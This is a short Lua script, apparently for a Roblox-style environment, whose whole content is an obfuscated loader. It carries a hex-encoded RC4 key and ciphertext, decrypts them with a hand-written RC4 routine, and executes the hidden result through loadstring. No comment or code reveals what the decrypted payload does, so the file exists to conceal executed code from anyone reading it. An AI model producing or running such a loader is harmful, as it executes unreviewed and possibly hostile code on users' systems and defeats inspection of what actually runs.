--[[ ⚓ El Capitan on top ]]
local k="6eec50252670c3da2dbf7bd2c7418e2df27ae7458b1b6926619a3619f95e005f"
local d="7203eca8ef5341cdc51eb02482961f5db25af76c6d3586b675364037ade94a94f5b6bc3aca382940e86a213010fc1bae1b027ada25b1fbcbf35181aa13dd43648f36c659ca5a171271a7fb1f875f2474b17d582fc1f69ebc7249999e961126de0aa9891b27d05c4a7a8c40049ae36606368fa075ec62ae4a730c9f0a2a0c3fe3400c8bae2f1f471b7c242672ed9f3262ea13a3a6476d8c8e807f2e5aa23458eef17d0c8c411b70a0d479b0e8f941d4dd08992f9bab86ea9c89b24542dc531e841d7f0ed9d1d64b8f2da74a5d01d9e2bd178e7b37d0d85135f62882af9f245dae3747029bfeb6ef2855bccc599c24cd3e5cda35e29d5bc76ccd92385cec04f4e7da8a39aa0685fe066ff8d572aa77669f8c83a9bd8a9422b6b5240179f885f68bf04ee9276af2e53255a522f19f548c4cc7a997a0c8c1b1bcfdbeb011b0f338617137f8c7f50630d8754f8dc02fbae8367447aa04002f21694a2088730320a6357a96427e1e3674cf9f07fc68ae5857f807ccefe9e5ba3ec8ed1b761f0f2c16f51dc465c7b9d9db3d606e6474958fae62697139f8"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
